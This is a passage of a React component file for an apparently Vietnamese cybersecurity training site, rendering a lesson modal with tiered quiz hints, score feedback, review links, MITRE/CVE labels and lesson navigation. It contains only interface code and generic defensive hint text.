                      <Lightbulb className="w-3.5 h-3.5 text-t-warn" />
                      <span>Gợi ý phân tích theo từng mức:</span>
                    </span>
                    <div className="flex gap-1.5 flex-wrap">
                      {[1, 2, 3].map((tier) => (
                        <button
                          key={tier}
                          type="button"
                          onClick={() =>
                            setRevealedHintTier(revealedHintTier === tier ? tier - 1 : tier)
                          }
                          className={`px-2.5 py-1 rounded-md text-[11px] font-mono-tech transition-colors cursor-pointer border whitespace-nowrap ${
                            revealedHintTier >= tier
                              ? "bg-t-warn-bg border-t-warn/25 dark:border-t-warn/40 text-t-warn font-semibold"
                              : "bg-t-surface-2 border-t-border text-t-text-3 hover:text-t-text"
                          }`}
                        >
                          Mức {tier}{" "}
                          {tier === 1 ? "(Khái niệm)" : tier === 2 ? "(Cú pháp)" : "(Phương pháp)"}
                        </button>
                      ))}
                    </div>
                  </div>

                  {revealedHintTier >= 1 && (
                    <div className="p-3 rounded-lg bg-t-bg border border-t-warn/25 dark:border-t-warn/30 text-xs space-y-1 font-sans">
                      <div className="font-mono-tech font-semibold text-t-warn flex items-center gap-1.5 text-[11px]">
                        <Lightbulb className="w-3.5 h-3.5" />
                        <span>GỢI Ý MỨC 1: KHÁI NIỆM CỐT LÕI</span>
                      </div>
                      <p className="text-t-text-3">
                        {lesson.quiz?.hints?.[0]?.text ||
                          "Xem lại bản chất cơ chế xử lý dữ liệu đầu vào và ranh giới tin cậy của trình duyệt hoặc máy chủ."}
                      </p>
                    </div>
                  )}

                  {revealedHintTier >= 2 && (
                    <div className="p-3 rounded-lg bg-t-bg border border-t-accent/25 dark:border-t-accent/30 text-xs space-y-1 font-sans">
                      <div className="font-mono-tech font-semibold text-t-accent flex items-center gap-1.5 text-[11px]">
                        <Search className="w-3.5 h-3.5" />
                        <span>GỢI Ý MỨC 2: KỸ THUẬT &amp; CÚ PHÁP</span>
                      </div>
                      <p className="text-t-text-3">
                        {lesson.quiz?.hints?.[1]?.text ||
                          "Đối chiếu các tham số, cờ giao thức hoặc hàm xử lý được minh họa trong phần Mã nguồn & Bản vá."}
                      </p>
                    </div>
                  )}

                  {revealedHintTier >= 3 && (
                    <div className="p-3 rounded-lg bg-t-bg border border-t-ok/25 dark:border-t-ok/30 text-xs space-y-1 font-sans">
                      <div className="font-mono-tech font-semibold text-t-ok flex items-center gap-1.5 text-[11px]">
                        <Target className="w-3.5 h-3.5" />
                        <span>GỢI Ý MỨC 3: NGUYÊN LÝ PHÒNG THỦ</span>
                      </div>
                      <p className="text-t-text-3">
                        {lesson.quiz?.hints?.[2]?.text ||
                          "Áp dụng nguyên lý Least Privilege, tách biệt dữ liệu với mã lệnh và kiểm soát chặt chẽ đầu vào ở phía server."}
                      </p>
                    </div>
                  )}
                </div>

                {/* Quiz Feedback After Submission */}
                {quizSubmitted && lastAttemptResult && (
                  <div className="mt-4 p-4 rounded-xl bg-t-bg border border-t-border text-xs space-y-3">
                    <div className="flex items-center justify-between font-mono-tech pb-2.5 border-b border-t-border flex-wrap gap-2">
                      <div className="flex items-center gap-2 font-semibold">
                        {lastAttemptResult.lastScore >= 80 ? (
                          <>
                            <Check className="w-4 h-4 text-t-ok" />
                            <span className="text-t-ok">
                              ĐẠT CHUẨN: {lastAttemptResult.lastScore}/100 ({lastAttemptResult.correctCount}/{lastAttemptResult.totalQuestions} câu đúng)
                            </span>
                          </>
                        ) : (
                          <>
                            <AlertTriangle className="w-4 h-4 text-t-crit" />
                            <span className="text-t-crit">
                              CHƯA ĐẠT: {lastAttemptResult.lastScore}/100 ({lastAttemptResult.correctCount}/{lastAttemptResult.totalQuestions} câu đúng · Cần &gt;= 80/100)
                            </span>
                          </>
                        )}
                      </div>

                      <div className="flex items-center gap-2">
                        <span className="px-2 py-0.5 rounded text-[10px] font-bold border bg-t-accent-bg text-t-accent border-t-accent/25 dark:border-t-accent/30">
                          CAO NHẤT: {lastAttemptResult.bestScore}/100
                        </span>
                        <span
                          className={`px-2 py-0.5 rounded text-[10px] font-bold border ${
                            lastAttemptResult.bestScore >= 80
                              ? "bg-t-ok-bg text-t-ok border-t-ok/25 dark:border-t-ok/30"
                              : "bg-t-crit-bg text-t-crit border-t-crit/25 dark:border-t-crit/30"
                          }`}
                        >
                          {lastAttemptResult.bestScore >= 80 ? "ĐẠT (>= 80)" : "CHƯA ĐẠT (< 80)"}
                        </span>
                      </div>
                    </div>

                    {lastAttemptResult.lastScore < 80 && (
                      <div className="p-3.5 rounded-xl bg-t-warn-bg border border-t-warn/25 dark:border-t-warn/30 space-y-2">
                        <div className="flex items-center gap-2 font-mono-tech font-semibold text-t-warn text-[11px]">
                          <BookOpen className="w-4 h-4" />
                          <span>ÔN TẬP TRỌNG TÂM ĐỂ NÂNG ĐIỂM &gt;= 80/100</span>
                        </div>
                        <p className="text-[11px] leading-relaxed text-t-warn dark:text-t-warn/90 font-sans">
                          Điểm lần này là <strong>{lastAttemptResult.lastScore}/100</strong>. Hãy xem lại giải thích từng câu ở trên hoặc đối chiếu phần lý thuyết, mô phỏng và bản vá của bài <strong>{lesson.title}</strong> rồi làm lại để đạt điểm cao nhất mới:
                        </p>
                        <div className="flex flex-wrap gap-2 pt-1 font-mono-tech text-[11px]">
                          <button
                            type="button"
                            onClick={() => setActiveTab("theory")}
                            className="px-3 py-1.5 rounded-lg bg-t-surface border border-t-border text-t-text hover:border-t-accent-hover transition-colors cursor-pointer inline-flex items-center gap-1.5"
                          >
                            <BookOpen className="w-3.5 h-3.5 text-t-accent" />
                            <span>Ôn lại Lý thuyết</span>
                          </button>
                          <button
                            type="button"
                            onClick={() => setActiveTab("diagram")}
                            className="px-3 py-1.5 rounded-lg bg-t-surface border border-t-border text-t-text hover:border-t-accent-hover transition-colors cursor-pointer inline-flex items-center gap-1.5"
                          >
                            <FlaskConical className="w-3.5 h-3.5 text-t-accent" />
                            <span>Xem Mô phỏng Cơ chế</span>
                          </button>
                          <button
                            type="button"
                            onClick={() => setActiveTab("code")}
                            className="px-3 py-1.5 rounded-lg bg-t-surface border border-t-border text-t-text hover:border-t-accent-hover transition-colors cursor-pointer inline-flex items-center gap-1.5"
                          >
                            <ShieldCheck className="w-3.5 h-3.5 text-t-ok" />
                            <span>Xem Bản vá Code</span>
                          </button>
                        </div>
                      </div>
                    )}

                    <div className="p-2.5 rounded-lg bg-t-surface border border-t-border flex items-center justify-between text-[11px] font-mono-tech flex-wrap gap-2">
                      <span className="text-t-warn">
                        MITRE: <strong>{lesson.mitre}</strong>
                      </span>
                      <span className="text-t-accent">
                        {lesson.cve}
                      </span>
                      <button
                        type="button"
                        onClick={() => launchLessonLab(course.labId)}
                        className="px-2.5 py-1 rounded bg-t-accent-bg text-t-accent border border-t-accent/25 hover:bg-t-accent-bg transition-colors cursor-pointer"
                      >
                        Thực hành trong Lab →
                      </button>
                    </div>

                    <div className="pt-1 flex items-center justify-between gap-2 flex-wrap">
                      <button
                        type="button"
                        onClick={handleResetQuiz}
                        className="px-4 py-2 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white font-semibold text-xs inline-flex items-center gap-1.5 transition-colors cursor-pointer"
                      >
                        <RotateCcw className="w-3.5 h-3.5" />
                        <span>Làm lại quiz (lấy điểm cao nhất)</span>
                      </button>
                      <span className="text-[11px] font-mono-tech text-t-text-3">
                        Cần đạt trung bình cả khóa &gt;= 95/100 để nhận chứng chỉ mới
                      </span>
                    </div>
                  </div>
                )}
              </div>
            ) : (
              <div className="p-8 text-center text-t-text-3 font-mono-tech text-xs bg-t-surface rounded-xl border border-t-border">
                Không có câu hỏi trắc nghiệm cho bài này. Hãy chuyển sang phần Mô phỏng hoặc Thực hành Sandbox.
              </div>
            )}
          </div>
        )}
      </div>

      {/* ====================================================================
          5. MODAL FOOTER CONTROLS
         ==================================================================== */}
      <div className="px-6 py-4 border-t border-t-border bg-t-surface flex flex-col sm:flex-row items-center justify-between gap-3">
        <div className="flex items-center gap-2 w-full sm:w-auto">
          <button
            type="button"
            onClick={prevLesson}
            disabled={lessonIndex === 0}
            className="flex-1 sm:flex-none px-3.5 py-2 rounded-lg bg-t-surface-2 hover:bg-t-hover disabled:opacity-40 text-t-text font-mono-tech text-xs inline-flex items-center justify-center gap-1.5 transition-colors cursor-pointer border border-t-border"
          >
            <ChevronLeft className="w-4 h-4" />
            <span>Bài Trước</span>
          </button>

          <span className="text-xs font-mono-tech text-t-text-3 hidden sm:inline px-2">
            {lessonIndex + 1} / {totalLessons}
          </span>

          <button
            type="button"
            onClick={nextLesson}
            className="flex-1 sm:flex-none px-4 py-2 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white font-semibold text-xs inline-flex items-center justify-center gap-1.5 transition-colors cursor-pointer"
          >
            <span>{lessonIndex < totalLessons - 1 ? "Bài Tiếp Theo" : "Hoàn Tất Học Phần"}</span>
            <ChevronRight className="w-4 h-4" />
          </button>
        </div>

        <div className="flex items-center gap-2 w-full sm:w-auto justify-end">
          <button
            type="button"
            onClick={closeLessonModal}
            className="px-4 py-2 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text-3 text-xs font-semibold transition-colors cursor-pointer border border-t-border"
          >
            Đóng Bài Học
          </button>
        </div>
      </div>
    </div>
  )
}

export function InteractiveLessonModal() {
  const {
    activeLessonModal,
    closeLessonModal,
    nextLesson,
    prevLesson,
    toggleLesson,
    completedLessons,
    launchLessonLab,
    submitQuizAttempt,
    quizResults,
  } = useLearningStore()

  const [searchParams] = useSearchParams()
  const rawTab = searchParams.get("tab") || "theory"
  const [activeTab, setActiveTab] = useState(VALID_TABS.has(rawTab) ? rawTab : "theory")

  useEffect(() => {
    if (!activeLessonModal) return undefined
    const handleKeyDown = (e) => {
      if (e.key === "Escape") closeLessonModal()
    }
    window.addEventListener("keydown", handleKeyDown)
    return () => window.removeEventListener("keydown", handleKeyDown)
  }, [activeLessonModal, closeLessonModal])

  if (!activeLessonModal) return null

  const { course, lesson, lessonIndex } = activeLessonModal

  return createPortal(
    <div
      role="dialog"
      aria-modal="true"
      aria-labelledby="lesson-modal-title"
      onClick={closeLessonModal}
      className="fixed inset-0 z-50 flex items-center justify-center p-2 sm:p-4 md:p-6 bg-slate-950/60 dark:bg-black/80 backdrop-blur-xs"
    >
      <LessonModalContent
        key={`${course.id}:${lesson.id}`}
        course={course}
        lesson={lesson}
        lessonIndex={lessonIndex}
        activeTab={activeTab}
        setActiveTab={setActiveTab}
        closeLessonModal={closeLessonModal}
        nextLesson={nextLesson}
        prevLesson={prevLesson}
        toggleLesson={toggleLesson}
        completedLessons={completedLessons}
        launchLessonLab={launchLessonLab}
        submitQuizAttempt={submitQuizAttempt}
        quizResults={quizResults}
      />
    </div>,
    document.body
  )
}

export default InteractiveLessonModal
